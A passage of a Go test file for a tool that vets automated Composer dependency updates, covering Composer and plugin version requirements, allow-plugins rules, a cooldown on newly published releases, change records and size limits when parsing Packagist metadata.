		{"composer-plugin-api of another major", a2("composer-plugin-api", "^1.0"), CategoryManual, ReasonUnexplainedDiff, "requires composer-plugin-api ^1.0, and the Composer the update ran with has 2.11.0"},
		{"composer-runtime-api that the Composer has", a2("composer-runtime-api", "^2.0"), "", "", ""},
		{"composer-runtime-api of a later version", a2("composer-runtime-api", "^2.3"), CategoryManual, ReasonUnexplainedDiff, "requires composer-runtime-api ^2.3"},
		{"composer that the Composer has", a2("composer", ">=2.5"), "", "", ""},
		{"a later composer", a2("composer", ">=2.12"), CategoryManual, ReasonUnexplainedDiff, "requires composer >=2.12, and the Composer the update ran with has 2.11.3"},
		{"a requirement on composer that cannot be compared", a2("composer", "not^^"), CategoryManual, ReasonUnexplainedDiff, "cannot be compared"},
		{"a conflict with composer that applies", aConflict("composer", "^2.11"), CategoryManual, ReasonUnexplainedDiff, "conflicts with composer ^2.11, and the Composer the update ran with has 2.11.3"},
		{"a conflict with composer that does not", aConflict("composer", "<2.3"), "", "", ""},
		{"a conflict with composer-plugin-api that applies", aConflict("composer-plugin-api", "^2.0"), CategoryManual, ReasonUnexplainedDiff, "conflicts with composer-plugin-api"},
		{"a conflict with composer-runtime-api that applies", aConflict("composer-runtime-api", ">=2.2"), CategoryManual, ReasonUnexplainedDiff, "conflicts with composer-runtime-api"},
	} {
		t.Run(c.name, func(t *testing.T) {
			w := newCkWorld(t)
			c.mutate(w)
			if c.reason == "" {
				w.wantAccepted()
				return
			}
			w.wantRefused(c.category, c.reason, c.detail)
		})
	}
	t.Run("php-64bit that was required before", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.before, "l/lib").require = map[string]string{"php-64bit": "*"}
		pkgIn(w.after, "l/lib").require = map[string]string{"php-64bit": "*"}
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "php-64bit": "*"}
		w.wantAccepted()
	})
	t.Run("php-64bit that composer.json required before", func(t *testing.T) {
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "php-64bit", "*", "a/a", "^1.0", "l/lib", "^2.0"), req("t/test", "*"))
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "php-64bit": "*"}
		w.wantAccepted()
	})
	t.Run("a requirement the same package had before", func(t *testing.T) {
		w := newCkWorld(t)
		w.before[0].require["composer-plugin-api"] = "^2.0"
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "composer-plugin-api": "^2.0"}
		ch := w.wantAccepted()
		if len(ch.ComposerRequirements) != 0 {
			t.Errorf("change = %s", changeText(ch))
		}
	})
}

func TestCheckComposerUpdateSymfonyFlex(t *testing.T) {
	build := func(t *testing.T, version string) *ckWorld {
		w := newCkWorld(t)
		w.manifest = composerJSONText("me/app", req("php", ">=8.1", "a/a", "^1.0", "l/lib", "^2.0", "symfony/console", "^6.0"), req("t/test", "*"))
		w.flex = "6.4.*"
		w.before = append(w.before, cp("symfony/console", "v6.4.1"))
		w.after = append(w.after, cp("symfony/console", version))
		w.targets = append(w.targets, [3]string{"symfony/console", "v6.4.1", version})
		return w
	}
	t.Run("inside the range", func(t *testing.T) {
		build(t, "v6.4.9").wantAccepted()
	})
	t.Run("outside the range", func(t *testing.T) {
		build(t, "v6.5.0").wantRefused(CategoryManual, ReasonComposerFixOutsideRequirement, "extra.symfony.require of composer.json (6.4.*) holds the symfony packages to a range it is outside")
	})
	t.Run("a package that is not a symfony package", func(t *testing.T) {
		w := newCkWorld(t)
		w.flex = "6.4.*"
		w.wantAccepted()
	})
}

func TestCheckComposerUpdatePlugins(t *testing.T) {
	build := func(t *testing.T, allow string) *ckWorld {
		w := newCkWorld(t)
		members := []string{}
		if allow != "" {
			members = append(members, `"config":{"allow-plugins":`+allow+`}`)
		}
		w.manifest = phpManifest(members...)
		w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "p/plugin": "^1.0"}
		w.after = append(w.after, cp("p/plugin", "1.0.0").ofType("composer-plugin"))
		return w
	}
	const refusal = "config.allow-plugins of composer.json neither allows nor refuses it by name"
	t.Run("a new plugin that is allowed by name", func(t *testing.T) {
		build(t, `{"p/plugin":true}`).wantAccepted()
	})
	t.Run("a new plugin that is refused by name", func(t *testing.T) {
		build(t, `{"p/plugin":false}`).wantAccepted()
	})
	t.Run("a new plugin that is not named", func(t *testing.T) {
		build(t, `{"other/plugin":true}`).wantRefused(CategoryManual, ReasonComposerPluginAdded, refusal)
	})
	t.Run("a new plugin with no allow-plugins", func(t *testing.T) {
		build(t, "").wantRefused(CategoryManual, ReasonComposerPluginAdded, refusal)
	})
	t.Run("a new plugin that only a wildcard covers", func(t *testing.T) {
		build(t, `{"p/*":true}`).wantRefused(CategoryManual, ReasonComposerPluginAdded, refusal)
	})
	t.Run("allow-plugins set to true for all", func(t *testing.T) {
		build(t, `true`).wantRefused(CategoryManual, ReasonComposerPluginAdded, refusal)
	})
	t.Run("a package that was a plugin already", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.before, "b/b").typ = "composer-plugin"
		pkgIn(w.after, "b/b").typ = "composer-plugin"
		pkgIn(w.after, "b/b").version = "1.2.1"
		w.wantAccepted()
	})
	t.Run("a package that becomes a plugin", func(t *testing.T) {
		w := newCkWorld(t)
		pkgIn(w.after, "b/b").typ = "composer-plugin"
		pkgIn(w.after, "b/b").version = "1.2.1"
		w.wantRefused(CategoryManual, ReasonComposerPluginAdded, "b/b 1.2.1")
	})
}

// --- the cooldown period ---

func TestCheckComposerUpdateCooldown(t *testing.T) {
	const period = 3 * 86400
	at := func(d time.Duration) string { return phpNow.Add(-d).Format(time.RFC3339) }
	t.Run("old enough", func(t *testing.T) {
		w := newCkWorld(t)
		w.cooldown = period
		w.published["a/a 1.0.2"] = at(4 * 24 * time.Hour)
		w.wantAccepted()
	})
	t.Run("published exactly a period ago", func(t *testing.T) {
		w := newCkWorld(t)
		w.cooldown = period
		w.published["a/a 1.0.2"] = at(72 * time.Hour)
		w.wantAccepted()
	})
	t.Run("too young", func(t *testing.T) {
		w := newCkWorld(t)
		w.cooldown = period
		w.published["a/a 1.0.2"] = at(24 * time.Hour)
		f := w.wantRefused(CategoryDeferred, ReasonReleaseTooNew, "a/a 1.0.2 was published less than 3 days ago")
		retry := phpNow.Add(48 * time.Hour)
		if f.wait == nil || f.wait.Kind != releaseAgeWait || !f.wait.RetryAfter.Equal(retry) || !strings.Contains(f.detail, retry.Format(time.RFC3339)) {
			t.Errorf("wait = %+v, detail %s", f.wait, f.detail)
		}
	})
	t.Run("the youngest sets the time", func(t *testing.T) {
		w := newCkWorld(t)
		w.cooldown = period
		pkgIn(w.after, "b/b").version = "1.2.1"
		w.published["a/a 1.0.2"] = at(24 * time.Hour)
		w.published["b/b 1.2.1"] = at(2 * time.Hour)
		f := w.wantRefused(CategoryDeferred, ReasonReleaseTooNew, "a/a 1.0.2, b/b 1.2.1")
		if retry := phpNow.Add(-2 * time.Hour).Add(period * time.Second); !f.wait.RetryAfter.Equal(retry) {
			t.Errorf("retry = %v, want %v", f.wait.RetryAfter, retry)
		}
	})
	t.Run("no time of publication", func(t *testing.T) {
		w := newCkWorld(t)
		w.cooldown = period
		w.published["a/a 1.0.2"] = "-"
		w.wantRefused(CategoryManual, ReasonComposerReleaseUnverifiable, "gives no time of publication for a/a 1.0.2")
	})
	t.Run("a young version without a cooldown", func(t *testing.T) {
		w := newCkWorld(t)
		w.published["a/a 1.0.2"] = at(time.Minute)
		w.wantAccepted()
	})
	t.Run("a young version that stays is not looked at", func(t *testing.T) {
		w := newCkWorld(t)
		w.cooldown = period
		w.published["a/a 1.0.2"] = at(30 * 24 * time.Hour)
		w.published["b/b 1.2.0"] = at(time.Minute)
		w.wantAccepted()
	})
}

// --- the record of the change ---

func TestCheckComposerUpdateChangeRecord(t *testing.T) {
	w := newCkWorld(t)
	// b/b moves, c/c is added and d/d goes; a/a asks for new extensions and
	// for Composer; b/b has an extension that was required before.
	w.before = append(w.before, cp("d/d", "1.0.0"))
	w.before[0].require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "d/d": "^1.0"}
	pkgIn(w.before, "l/lib").require = map[string]string{"ext-json": "*"}
	pkgIn(w.after, "l/lib").require = map[string]string{"ext-json": "*"}
	w.a().require = map[string]string{"php": ">=8.0", "b/b": "^1.0", "c/c": "^1.0", "ext-mbstring": "*", "ext-json": "*", "lib-icu": ">=60", "composer-plugin-api": "^2.0"}
	pkgIn(w.after, "b/b").version = "1.2.1"
	pkgIn(w.after, "b/b").require = map[string]string{"composer-runtime-api": "^2.2"}
	w.after = append(w.after, cp("c/c", "1.1.0"))
	ch := w.wantAccepted()
	if len(ch.Targets) != 1 || ch.Targets[0] != (ComposerPackageChange{"a/a", "1.0.0", "1.0.2"}) {
		t.Errorf("targets = %+v", ch.Targets)
	}
	want := []ComposerPackageChange{{"b/b", "1.2.0", "1.2.1"}, {"c/c", "", "1.1.0"}, {"d/d", "1.0.0", ""}}
	if len(ch.Others) != len(want) {
		t.Fatalf("others = %+v", ch.Others)
	}
	for i := range want {
		if ch.Others[i] != want[i] {
			t.Errorf("others[%d] = %+v, want %+v", i, ch.Others[i], want[i])
		}
	}
	if ch.PluginAPIFrom != "2.6.0" || ch.PluginAPITo != "2.11.0" {
		t.Errorf("plugin API %q to %q", ch.PluginAPIFrom, ch.PluginAPITo)
	}
	if strings.Join(ch.NewExtensions, ",") != "ext-mbstring,lib-icu" {
		t.Errorf("new extensions = %v", ch.NewExtensions)
	}
	wantReq := []ComposerToolRequirement{
		{"a/a", "1.0.2", "composer-plugin-api", "^2.0"},
		{"b/b", "1.2.1", "composer-runtime-api", "^2.2"},
	}
	if len(ch.ComposerRequirements) != len(wantReq) {
		t.Fatalf("requirements = %+v", ch.ComposerRequirements)
	}
	for i := range wantReq {
		if ch.ComposerRequirements[i] != wantReq[i] {
			t.Errorf("requirements[%d] = %+v, want %+v", i, ch.ComposerRequirements[i], wantReq[i])
		}
	}
}

func TestCheckComposerUpdateChangeRecordWithoutPluginAPIChange(t *testing.T) {
	w := newCkWorld(t)
	w.api = "2.11.0"
	ch := w.wantAccepted()
	if ch.PluginAPIFrom != "" || ch.PluginAPITo != "" || len(ch.NewExtensions) != 0 || len(ch.ComposerRequirements) != 0 {
		t.Errorf("change = %s", changeText(ch))
	}
}

func TestCheckComposerUpdateNeedsItsInputs(t *testing.T) {
	_, fail := checkComposerUpdate(context.Background(), nil, nil, composerCheckInput{})
	if fail == nil || fail.category != CategoryFailed || fail.reason != ReasonUpdateInputInvalid {
		t.Errorf("failure = %+v", fail)
	}
}

// --- what is read of a metadata file ---

func metadataBody(name string, releases []string, members ...string) []byte {
	body := `{"packages":{"` + name + `":[` + strings.Join(releases, ",") + `]}`
	for _, m := range members {
		body += "," + m
	}
	return []byte(body + "}")
}

func TestParsePackagistMetadataBounds(t *testing.T) {
	release := func(v string) string { return `{"name":"a/a","version":"` + v + `"}` }
	t.Run("more releases than a file may list", func(t *testing.T) {
		var rels []string
		for i := 0; i <= maxPackagistReleases; i++ {
			rels = append(rels, `{"version":"1.0.`+strconv.Itoa(i)+`"}`)
		}
		if _, err := parsePackagistMetadata(metadataBody("a/a", rels), "a/a"); !errors.Is(err, errPackagistOverLimit) {
			t.Errorf("err = %v", err)
		}
		if m, err := parsePackagistMetadata(metadataBody("a/a", rels[:len(rels)-1]), "a/a"); err != nil || len(m.Releases) != maxPackagistReleases {
			t.Errorf("the most a file may list: %v", err)
		}
	})
	t.Run("more advisories than a file may list", func(t *testing.T) {
		var advs []string
		for i := 0; i <= maxPackagistAdvs; i++ {
			advs = append(advs, `{"advisoryId":"PKSA-`+strconv.Itoa(i)+`","affectedVersions":"<1"}`)
		}
		body := metadataBody("a/a", []string{release("1.0.0")}, `"security-advisories":[`+strings.Join(advs, ",")+`]`)
		if _, err := parsePackagistMetadata(body, "a/a"); !errors.Is(err, errPackagistOverLimit) {
			t.Errorf("err = %v", err)
		}
	})
	t.Run("more fields than a release may carry", func(t *testing.T) {
		var fields []string
		for i := 0; i <= maxPackagistFields; i++ {
			fields = append(fields, `"f`+strconv.Itoa(i)+`":1`)
		}
		rel := `{"version":"1.0.0",` + strings.Join(fields, ",") + `}`
		if _, err := parsePackagistMetadata(metadataBody("a/a", []string{rel}), "a/a"); !errors.Is(err, errPackagistOverLimit) {
			t.Errorf("err = %v", err)
		}
	})
	t.Run("more links than a release may name", func(t *testing.T) {
		var links []string
		for i := 0; i <= maxPackagistLinks; i++ {
			links = append(links, `"v/p`+strconv.Itoa(i)+`":"*"`)
		}
		rel := `{"version":"1.0.0","require":{` + strings.Join(links, ",") + `}}`
		if _, err := parsePackagistMetadata(metadataBody("a/a", []string{rel}), "a/a"); !errors.Is(err, errPackagistOverLimit) {
			t.Errorf("a release with too many links: %v", err)
		}
	})
	t.Run("advisories that are not a list are refused", func(t *testing.T) {
		for _, v := range []string{`{"x":1}`, `"none"`, `5`, `true`} {
			if _, err := parsePackagistMetadata(metadataBody("a/a", []string{release("1.0.0")}, `"security-advisories":`+v), "a/a"); err == nil || !strings.Contains(err.Error(), "are not a list") {
				t.Errorf("%s: err = %v", v, err)
			}
		}
		// null is none.
		m, err := parsePackagistMetadata(metadataBody("a/a", []string{release("1.0.0")}, `"security-advisories":null`), "a/a")
		if err != nil || len(m.Advisories) != 0 || len(m.Releases) != 1 {
			t.Errorf("null: %v %+v", err, m)
		}
	})
	t.Run("advisories that are listed are read", func(t *testing.T) {
		m, err := parsePackagistMetadata(metadataBody("a/a", []string{release("1.0.0")}, `"security-advisories":[{"advisoryId":"PKSA-1","affectedVersions":"<1.0.1"}]`), "a/a")
		if err != nil || len(m.Advisories) != 1 || m.Advisories[0] != (PackagistAdvisory{"PKSA-1", "<1.0.1"}) {
			t.Errorf("%v %+v", err, m)
		}
	})
	t.Run("a list of links that is not empty", func(t *testing.T) {
		rel := `{"version":"1.0.0","require":["a/a"]}`
		if _, err := parsePackagistMetadata(metadataBody("a/a", []string{rel}), "a/a"); err == nil {
			t.Error("a non-empty list of links is read")
		}
		rel = `{"version":"1.0.0","require":[]}`
		if _, err := parsePackagistMetadata(metadataBody("a/a", []string{rel}), "a/a"); err != nil {
			t.Errorf("an empty list of links: %v", err)
		}
	})
	t.Run("packages given twice", func(t *testing.T) {
		body := []byte(`{"packages":{"a/a":[` + release("1.0.0") + `]},"packages":{"a/a":[` + release("1.0.1") + `]}}`)
		if _, err := parsePackagistMetadata(body, "a/a"); err == nil || !strings.Contains(err.Error(), "twice") {
			t.Errorf("err = %v", err)
		}
	})
	t.Run("minified of another type", func(t *testing.T) {
		for _, v := range []string{`5`, `true`, `["composer/2.0"]`, `"composer/3.0"`} {
			if _, err := parsePackagistMetadata(metadataBody("a/a", []string{release("1.0.0")}, `"minified":`+v), "a/a"); err == nil || !strings.Contains(err.Error(), "abbreviated") {
				t.Errorf("%s: err = %v", v, err)
			}
		}
		if _, err := parsePackagistMetadata(metadataBody("a/a", []string{release("1.0.0")}, `"minified":"composer/2.0"`), "a/a"); err != nil {
			t.Errorf("composer/2.0: %v", err)
		}
	})
	t.Run("more than the one package", func(t *testing.T) {
		body := []byte(`{"packages":{"a/a":[` + release("1.0.0") + `],"b/b":[]}}`)
		if _, err := parsePackagistMetadata(body, "a/a"); err == nil || !strings.Contains(err.Error(), "more than the one package") {
			t.Errorf("err = %v", err)
		}
	})
	t.Run("no package", func(t *testing.T) {
		if _, err := parsePackagistMetadata([]byte(`{"packages":{}}`), "a/a"); err == nil || !strings.Contains(err.Error(), "describes no package") {
			t.Errorf("err = %v", err)
		}
	})
	t.Run("many releases that carry one long type", func(t *testing.T) {
		long := strings.Repeat("t", 100000)
		rels := []string{`{"version":"1.0.0","type":"` + long + `"}`}
		for i := 1; i < 300; i++ {
			rels = append(rels, `{"version":"1.0.`+strconv.Itoa(i)+`"}`)
		}
		m, err := parsePackagistMetadata(metadataBody("a/a", rels, `"minified":"composer/2.0"`), "a/a")
		if err != nil || len(m.Releases) != 300 || m.Releases[299].Type != long {
			t.Fatalf("err = %v", err)
		}
	})
}

func TestComposerRunHoldsABoundedNumberOfFields(t *testing.T) {
	ctx := context.Background()
	idx := &fakePackagist{metas: map[string]*PackagistMetadata{}}
	for i, refs := range []int{maxPackagistHeldRefs - 10, 11, 5, 10} {
		name := "v/p" + strconv.Itoa(i)
		m := metaOf(name, prel("1.0.0"))
		m.refs = refs
		idx.metas[name] = m
	}
	run := newComposerRun()
	if _, err := run.metadata(ctx, idx, "v/p0"); err != nil {
		t.Fatal(err)
	}
	// One more field than the files kept may carry together.
	if _, err := run.metadata(ctx, idx, "v/p1"); !errors.Is(err, errPackagistTotal) {
		t.Errorf("err = %v", err)
	}
	if _, kept := run.meta["v/p1"]; kept {
		t.Error("the file that was over the bound is kept")
	}
	// One release of another file does not count against it, and a smaller
	// file still fits.
	if _, found, err := run.release(ctx, idx, "v/p1", "1.0.0"); err != nil || !found {
		t.Errorf("release: %v %v", found, err)
	}
	if _, err := run.metadata(ctx, idx, "v/p3"); err != nil {
		t.Errorf("a file that fits: %v", err)
	}
	if _, err := run.metadata(ctx, idx, "v/p2"); !errors.Is(err, errPackagistTotal) {
		t.Errorf("a file over the bound after it: %v", err)
	}
}
